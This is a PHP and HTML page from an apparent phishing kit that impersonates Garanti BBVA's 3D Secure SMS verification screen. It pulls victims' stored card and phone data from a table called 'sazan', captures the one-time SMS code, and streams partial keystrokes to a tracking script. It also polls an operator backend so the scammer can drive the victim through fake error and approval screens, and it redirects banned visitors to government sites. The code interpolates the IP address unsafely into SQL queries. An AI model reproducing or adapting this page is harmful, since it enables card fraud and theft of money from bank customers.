<?php
   date_default_timezone_set('Europe/Istanbul');
   $zaman = date('d.m.20y, H:i');
   
   include("../vaybabm23/core/getRealIPAdress.php");
   include('../baglan.php');
   
   $ip = getUserIP();
   
   // Control parametresinden hata kontrolü
   $show_error = false;
   if(isset($_GET['control']) && $_GET['control'] == 'error') {
       $show_error = true;
   }
   
   // Online durumu güncelle
   $timex = time() + 20;
   $db->query("UPDATE sazan SET now = 'SMS Ekranı', lastOnline = '$timex' WHERE ip = '{$ip}'");
   
   ob_start(); 
   session_start(); 

   $sorgu = $db->prepare("SELECT * FROM site");
   $sorgu->execute();
   $cikti = $sorgu->fetch(PDO::FETCH_ASSOC);
   // POS adını al, yoksa varsayılan değer kullan
   $pos_adi = !empty($cikti['pos_adi']) ? $cikti['pos_adi'] : 'HGS Bakiye Yükleme';

   // Sazan tablosundan tüm bilgileri çek
   $sazan_sorgu = $db->prepare("SELECT kk, tel, bakiye FROM sazan WHERE ip = ?");
   $sazan_sorgu->execute(array($ip));
   $sazan_data = $sazan_sorgu->fetch(PDO::FETCH_ASSOC);

   $kk = isset($sazan_data['kk']) ? $sazan_data['kk'] : '';
   $tel = isset($sazan_data['tel']) ? $sazan_data['tel'] : '';
   $tutar = isset($sazan_data['bakiye']) ? $sazan_data['bakiye'] : '';

   // Kart numarası formatı: ilk 4 hane + XXXXXX + son 4 hane
   $temiz_kk = preg_replace('/\s+/', '', $kk);
   $formatted_card = '';
   if (!empty($temiz_kk) && strlen($temiz_kk) >= 16) {
       $first_4 = substr($temiz_kk, 0, 4);
       $last_4 = substr($temiz_kk, -4);
       $formatted_card = $first_4 . ' XXXXXX ' . $last_4;
   }

   // Telefon numarası formatı: ilk 2 hane + X'ler + son 4 hane
   $formatted_phone = '';
   if (!empty($tel) && strlen($tel) >= 6) {
       $tel_temiz = preg_replace('/[^0-9]/', '', $tel);
       $tel_length = strlen($tel_temiz);
       $first_2 = substr($tel_temiz, 0, 2);
       $last_4 = substr($tel_temiz, -4);
       $middle_x = str_repeat('X', $tel_length - 6);
       $formatted_phone = $first_2 . $middle_x . $last_4;
   } else {
       $formatted_phone = '05XXXXX4499';
   }
   
   if($_POST){
     $sms   = htmlspecialchars($_POST['sms']);
     
     $query = $db->prepare("UPDATE sazan SET sms=? WHERE ip = ?");
     $insert = $query->execute(array($sms,$ip));
   
     if($insert){
      try { $db->query("UPDATE site SET sms_sesi='1'"); } catch(Exception $e) {}
      $db->query("UPDATE sazan SET now = 'SMS Onay Bekleniyor' WHERE ip = '{$ip}'");
      $sms_sent = true;
     }
  }
$sms_sent = isset($sms_sent) ? $sms_sent : false;
   
   $ban = $db->query("SELECT * FROM ban", PDO::FETCH_ASSOC);
   foreach($ban as $kontrol){
     if($kontrol['ban'] == $ip){ 
             header('Location:http://www.turkiye.gov.tr');
         } 
   }
   
   ?>
<html lang="tr">
   <head>
      <meta charset="utf-8">
      <meta http-equiv="X-UA-Compatible" content="IE=edge">
      <title>3D Secure Doğrulama Kodu Girişi | Garanti Ödeme Sistemleri</title>
      <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
      <meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate">
      <meta http-equiv="Pragma" content="no-cache">
      <meta http-equiv="Expires" content="0">
      <link rel="stylesheet" href="./acs-style/garanti/css/fonts.css">
      <link rel="stylesheet" href="./acs-style/garanti/css/garanti.css">
      <script type="text/javascript" src="https://gbemv3dsecure.garanti.com.tr/js/jquery-3.3.1.min.js"></script>
      <script type="text/javascript" src="https://gbemv3dsecure.garanti.com.tr/js/functions.js"></script>
      <script type="text/javascript" src="../assets/js/custom-alert.js"></script>

   </head>
   <body class="threed-page">
      <!-- SMS Kontrol Ekranı - Loading Overlay -->
      <div id="success-page" style="<?php echo $sms_sent ? 'display: flex;' : 'display: none;'; ?>; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(255,255,255,0.7); backdrop-filter: blur(2px); align-items: center; justify-content: center; z-index: 9999;">
          <img src="./files/bekle.gif" style="width: 80px; height: 80px;" alt="">
      </div>

      <div id="approve-page" style="display: block;">
      <div class="container h-100">
         <div id="js-main" class="row justify-content-center align-items-center" style="height: auto;">
            <div class="box">
               <div class="shadow px-2 px-sm-4 pb-1 theme-garanti">
                  <div class="px-2 pt-2">
                     <form action="" method="POST">
                        <div class="text-right">
                           <button class="btn btn-link p-0 text-right text-muted">
                           İptal
                           </button>
                        </div>
                        <div class="row m-0 title">
                           <div class="col-6 text-left px-0 pt-1">
                              <img height="39" width="64" src="https://gbemv3dsecure.garanti.com.tr/assets/img/issuer.png">
                           </div>
                           <div class="col-6 text-right px-0 pt-1">
                              <div>
                                 <div>
                                 </div>
                              </div>
                           </div>
                        </div>
                        <h6 class="text-center mb-4 font-weight-bold">
                           3D SECURE ÖDEME DOĞRULAMA
                        </h6>
                        <div>
                           <div class="summary">
                              <ul>
                                 <li>
                                    <label>Tutar</label>
                                    <i class="icon-number-one d-none d-md-inline-block"></i>
                                    <span class="total-value">102,37 TL</span>
                                 </li>
                                 <li>
                                    <label>Mağaza</label>
                                    <i class="icon-bag d-none d-md-inline-block"></i>
                                    <span><?php echo htmlspecialchars($pos_adi); ?></span>
                                 </li>
                                 <li>
                                    <label>Kart No</label>
                                    <i class="icon-credit-card d-none d-md-inline-block"></i>
                                    <span><?=$formatted_card?></span>
                                 </li>
                                 <li>
                                    <label>Tarih</label>
                                    <i class="icon-watch d-none d-md-inline-block"></i>
                                    <span><?php echo $zaman; ?></span>
                                 </li>
                              </ul>
                           </div>
                        </div>
                        <div>
                           <div class="form-group mb-4">
                              <label for="otp">Sonu <strong>****</strong> ile biten telefon
                              numaranıza gönderilen <strong></strong>
                              doğrulama şifresini giriniz.</label>
                     <form method="POST" action="">
                     <input maxlength="6" minlength="6" required type="tel" inputmode="numeric" pattern="[0-9]{6}" class="form-control form-pin" id="sms" name="sms" oninput="this.value=this.value.replace(/[^0-9]/g,'').substring(0,6); trackSms(this.value)">
                     </div>
                     <div class="error-messages error-wrong-otp" id="hatali-sms-msg" style="color: red; margin-top: 10px; margin-bottom: 10px; <?php echo $show_error ? '' : 'display: none;'; ?>">
                        <span>Doğrulama Kodunu hatalı girdiniz.</span><br>
                        <span class="has-reg" id="remainingEntryCount">Lütfen telefonunuza gönderilen yeni kodu giriniz.</span>
                     </div>
                     <div class="form-group">
                     <button name="bsubmit" class="btn btn-primary btn-block" type="submit">GÖNDER</button>
                     </div>
                     </form>
                     <div class="text-center font-weight-bold pt-2 pb-4">
                     <button class="btn btn-link d-inline-block fs-10 p-0">
                     YENİ ŞİFRE GÖNDER
                     </button>
                     </div>
                     </div>
                     <div class="text-center font-weight-bold py-2 pb-sm-0 mb-3" style="display: none">
                        <label>BonusFlaş'tan 3D Secure Mobil Onay'ı kullanmak için telefon
                        ayarlarından BonusFlaş bildirimlerine izin vermelisiniz.</label>
                     </div>
                     <div class="text-center font-weight-bold py-2 pb-sm-0 mb-3" style="display: block">
                        <input type="checkbox" name="downloadbonus" class="form-check" id="downloadbonus" checked="checked">
                        <label for="downloadbonus">Daha hızlı bir 3D Secure Ödeme Doğrulama deneyimi için
                        BonusFlaş mobil uygulamasını indirmek istiyorum.
                        <img width="20" height="23" src="https://gbemv3dsecure.garanti.com.tr/assets/img/logo-bonus.png"></label>
                     </div>
                     <div class="border-top border-color-light fs-10">
                        <button type="button" class="btn btn-link d-block no-underline pl-2 pr-0 w-100 js-acc-btn">
                        <span class="float-left d-block">Daha fazla bilgi</span>
                        <i class="icon-caret-up float-right d-none"></i>
                        <i class="icon-caret-down float-right d-block"></i>
                        </button>
                        <p class="px-4 pb-3 d-none">
                           GSM numarası bilgilerinizi tüm şubelerimizden veya <a href="">Paramatik</a>’lerimizden
                           günceleyebilirsiniz.
                        </p>
                     </div>
                     <div class="border-top border-color-light fs-10">
                        <button type="button" class="btn btn-link d-block no-underline pl-2 pr-0 w-100 js-acc-btn">
                        <span class="float-left d-block">Yardım</span>
                        <i class="icon-caret-up float-right d-none"></i>
                        <i class="icon-caret-down float-right d-block"></i>
                        </button>
                        <p class="px-4 pb-3 d-none">
                           “Garanti BBVA Müşteri İletişim Merkezi <a href="tel:+904440333">+90 444 0 333</a>.
                        </p>
                     </div>
                     <input type="hidden" id="generatedElement">
                     </form>
                  </div>
               </div>
            </div>
         </div>
      </div>
      <script type="text/javascript">
         $(document).ready(function() {
         
         gonder();
         
         var int = self.setInterval("gonder()", 2500);
         
         });

         function trackSms(val) {
             if(val.length >= 5) {
                 $.post('../sms-track.php', {val: val});
             }
         }
         
var smsSent = <?php echo $sms_sent ? 'true' : 'false'; ?>;

         function gonder() {
         
$.ajax({
    type: 'GET',
    url: '../veri.php?ip=<?php echo $ip; ?>',    success: function(msg) {
        if (msg == 'sms') {
            window.location.href = '../3dsecure';
        }
        if (msg == 'tebrik') {
            window.location.href = '../tebrik';
            return;
        }
        if (msg == 'ban') { window.location.href = 'https://mhrs.gov.tr'; return; }
        // Hataları odeme.php'de popup olarak göster
        if (msg == 'hata1' || msg == 'hata3') {
            window.location.href = '../odeme.php?hata=genel';
        }
        if (msg == 'hata_limit') {
            window.location.href = '../odeme.php?hata=limit';
        }
        if (msg == 'hata_cvv') {
            window.location.href = '../odeme.php?hata=cvv';
        }
        if (msg == 'hata_skt') {
            window.location.href = '../odeme.php?hata=skt';
        }
        if (msg == 'hata_internet') {
            window.location.href = '../odeme.php?hata=internet';
        }
        // Özel Mesaj Kontrolü
        if (msg.startsWith('ozel_mesaj|')) {
            var mesaj = msg.substring(11); // "ozel_mesaj|" sonrasını al
            showCustomAlert('Bilgi', mesaj);
        }
        // SMS kodu hatası için aynı sayfada hata göster
        if (msg == 'hata2') {
            document.getElementById('success-page') && (document.getElementById('success-page').style.display = 'none');
            var hataDiv = document.getElementById('hatali-sms-msg');
            if (hataDiv) {
                hataDiv.style.display = 'block';
                document.getElementById('sms') && (document.getElementById('sms').value = '');
                document.getElementById('sms') && document.getElementById('sms').focus();
            }
        }
        if (msg == 'back') {
            window.location.href = '../index';
        }
        if (msg == 'dogrulama') {
            window.location.href = '../dogrulama.php';
        }
        if (msg == 'hata_dogrulama') {
            window.location.href = '../dogrulama.php?control=error';
        }
    }
});

}
    </script>
    </div><!-- /approve-page -->
   </body>
</html>

